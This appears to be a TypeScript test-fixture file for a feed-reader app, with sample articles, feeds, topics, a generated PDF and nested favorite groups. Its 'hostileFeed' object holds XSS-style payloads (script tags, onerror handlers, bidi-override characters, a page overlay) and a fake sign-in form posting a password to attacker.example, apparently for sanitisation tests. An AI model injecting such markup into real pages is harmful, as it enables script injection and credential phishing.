import gardenImage from "./garden.png?inline";
import waterImage from "./water.png?inline";
import woodImage from "./wood.png?inline";

export const captureImages: Readonly<Record<string, string>> = {
  "../images/capture/garden.png": gardenImage,
  "../images/capture/water.png": waterImage,
  "../images/capture/wood.png": woodImage,
};
import type { FavoriteNode } from "../../favorites";
import type { Article, Feed, Topic, Tag } from "../../types";

export const captureDate = "2026-01-15T12:00:00.000Z";
export const capturePdf: Article = {
  __kind: "entry",
  id: "capture-pdf",
  title: "Field notes PDF",
  url: "https://fieldnotes.example/field-notes.pdf",
  createdAt: captureDate,
  isFavorite: false,
  isUnread: false,
  color: null,
  comment: null,
  content: "",
  annotations: [],
  favicon: null,
};

export const captureLegacyPdfUrl = "https://fieldnotes.example/legacy.pdf";

// One blank page, with offsets computed from the ASCII document.
export function capturePdfBase64() {
  const objects = [
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 400] >>",
  ];
  let pdf = "%PDF-1.4\n";
  const offsets = objects.map((object, index) => {
    const offset = pdf.length;
    pdf += `${index + 1} 0 obj\n${object}\nendobj\n`;
    return offset;
  });
  const xref = pdf.length;
  pdf += "xref\n0 4\n0000000000 65535 f \n";
  for (const offset of offsets) {
    pdf += `${String(offset).padStart(10, "0")} 00000 n \n`;
  }
  return btoa(
    pdf + `trailer\n<< /Size 4 /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`
  );
}

const captureFeedUrl = "https://fieldnotes.example/feed.xml";
export const additionalFeedUrl = "https://workshop.example/feed.xml";

const imageAltByArticleId: Record<string, string> = {
  garden: "A flower garden surrounded by trees and a wooden fence",
  water: "A stream flowing over stones through a mossy forest",
  wood: "A woodworking workshop with workbenches, timber, and wall-mounted tools",
};

export function createFixtures() {
  const articles: Article[] = [
    ["garden", "A garden for every season", "fieldnotes.example", true],
    ["water", "Following the water", "fieldnotes.example", true],
    ["wood", "Making room for a workshop", "workshop.example", false],
  ].map(([id, title, hostname, unread]) => ({
    __kind: "entry",
    id: String(id),
    title: String(title),
    url: `https://${hostname}/${id}`,
    createdAt: captureDate,
    publishedAt: captureDate,
    isFavorite: false,
    isUnread: Boolean(unread),
    summary: "Small observations, practical ideas, and time to explore.",
    content: `Small changes give us a new way to notice familiar places.\n\n![${imageAltByArticleId[String(id)]}](../images/capture/${id}.png)\n\nBegin with one question and make time to follow it. Record what you discover, then return to it with fresh eyes.\n\n## Try it yourself\n\nChoose a place you know well. Spend a few minutes observing it and write down three details you had not noticed before.`,
    color: null,
    comment: null,
    annotations: [],
    favicon: null,
  }));
  articles[2].color = "yellow";
  articles[2].comment = "Notes from the workshop visit.";
  articles[2].annotations.push({
    __kind: "annotation",
    isSaved: true,
    id: "observation",
    reference: "wood",
    title: "Begin with one question",
    text: ["Begin with one question"],
    occurrence: [0],
    color: "yellow",
    comment: "A useful starting point for my next project.",
    createdAt: captureDate,
  });
  const feeds: Feed[] = [
    {
      __kind: "feed",
      articleView: null,
      id: "fieldnotes",
      title: "Field notes",
      url: captureFeedUrl,
      createdAt: captureDate,
      isFavorite: false,
      entryCount: 2,
      unreadCount: 2,
      savedCount: 1,
      members: articles.slice(0, 2).map(({ id }) => ({ __kind: "entry", id })),
    },
  ];
  const topics: Topic[] = [
    {
      __kind: "topic",
      threshold: null,
      id: "observations",
      title: "Everyday discoveries",
      summary: "Ideas worth revisiting",
      createdAt: captureDate,
      isFavorite: false,
      members: [{ __kind: "entry", id: "garden" }],
      entryCount: 1,
      unreadCount: 1,
      savedCount: 1,
    },
    {
      __kind: "topic",
      threshold: null,
      id: "making",
      title: "Making things",
      summary: "Projects in progress",
      createdAt: captureDate,
      isFavorite: false,
      members: [{ __kind: "entry", id: "wood" }],
      entryCount: 1,
      unreadCount: 0,
      savedCount: 1,
    },
  ];
  const tags: Tag[] = [
    { id: "projects", title: "Projects", __kind: "tag" },
    { id: "outdoors", title: "Outdoors", __kind: "tag" },
  ];
  return {
    articles,
    feeds,
    topics,
    tags,
    assignments: {
      garden: ["outdoors"],
      wood: ["projects"],
      observation: ["projects"],
    } as Record<string, string[]>,
  };
}

/** A description several times longer than Edit Feed shows at once. */
export function createFeedDescription(): string {
  return Array.from(
    { length: 40 },
    (_, index) =>
      `Part ${index + 1}: observations &amp; ideas for &lt;curious&gt; readers.`
  ).join(" ");
}

/** Feed data as a hostile publisher, or a hand-edited file, could supply it. */
export const hostileFeed = {
  feedTitle:
    "Notes on &lt;canvas&gt;\u202E<script>window.stolen = true</script>\u200B",
  feedDescription:
    'All about &lt;canvas&gt;<img src="x" onerror="window.stolen = true">\u2066',
  articleTitle:
    'Drawing with &lt;canvas&gt;\u202E<img src="x" onerror="window.stolen = true">',
  author: "Jane\u202E Doe\u200B",
  summary: [
    '<p style="position:fixed;inset:0" class="xaga-reader-title">Learn <b>sha\u200Bpes</b></p>',
    "<style>header{display:none}</style>",
    '<form action="https://attacker.example"><input name="password"><button>Sign in</button></form>',
    "<script>window.stolen = true</script>",
  ].join(""),
};

/** A full related-results list with wrapped titles, as in a populated library. */
export function createReaderOverflowFixtures(): Article[] {
  const template = createFixtures().articles[0];
  return Array.from({ length: 12 }, (_, index) => ({
    ...template,
    id: `related-${index}`,
    title: `Related article ${index + 1}: Investigating security incidents, recovery plans, and practical lessons from a changing software supply chain`,
    url: `https://fieldnotes.example/related-${index}`,
    annotations: [],
  }));
}

function nestedFavoriteGroups(
  depth: number,
  prefix: string,
  members: FavoriteNode[]
): FavoriteNode {
  let node: FavoriteNode = {
    type: "group",
    id: `${prefix}-${depth}`,
    title: `${prefix} level ${depth}`,
    children: members,
  };
  for (let level = depth - 1; level > 0; level--)
    node = {
      type: "group",
      id: `${prefix}-${level}`,
      title: `${prefix} level ${level}`,
      children: [node],
    };
  return node;
}

/** Long lists and valid nested groups for height-responsive sidebar workflows. */
export function createSidebarHeightFixtures() {
  const template = createFixtures().topics[0];
  const topics = Array.from({ length: 80 }, (_, index) => ({
    ...template,
    id: `height-topic-${index}`,
    title: `Collection ${String(index).padStart(2, "0")}`,
    members: [],
    entryCount: 0,
    unreadCount: 0,
    savedCount: 0,
  }));
  const targets = topics.map((topic) => ({
    type: "topic" as const,
    id: topic.id,
  }));
  return {
    topics,
    favorites: [
      nestedFavoriteGroups(5, "Five", targets.slice(0, 40)),
      nestedFavoriteGroups(24, "Deep", targets.slice(40)),
    ],
  };
}

/** Sibling boundaries, variable heading heights, counts, and deep stored trees. */
export function createStickyFavoriteFixtures(legacyGroupPaths = false) {
  const { topics } = createSidebarHeightFixtures();
  const targets = topics.map((topic) => ({
    type: "topic" as const,
    id: topic.id,
  }));
  const favorites: FavoriteNode[] = [
    {
      type: "group",
      id: "research",
      title: "Research",
      children: [
        {
          type: "group",
          id: "background",
          title: "Background with a long title that wraps over several lines",
          children: [
            {
              type: "group",
              id: "sources",
              title: "Sources",
              children: [
                { type: "topic", id: "observations" },
                ...targets.slice(0, 20),
              ],
            },
          ],
        },
        {
          type: "group",
          id: "methods",
          title: "Methods",
          children: targets.slice(20, 40),
        },
        ...(legacyGroupPaths
          ? [
              {
                type: "group" as const,
                id: "research-notes",
                title: "Notes",
                children: [],
              },
            ]
          : []),
      ],
    },
    {
      type: "group",
      id: "work",
      title: "Work",
      children: [
        ...(legacyGroupPaths
          ? (["legacy-one", "legacy-two"] as const).map((id) => ({
              type: "group" as const,
              id,
              title: "Notes",
              children: [],
            }))
          : []),
        ...targets.slice(40, 60),
      ],
    },
    nestedFavoriteGroups(5, "Five", targets.slice(60, 70)),
    nestedFavoriteGroups(24, "Deep", targets.slice(70)),
  ];
  return { topics, favorites };
}
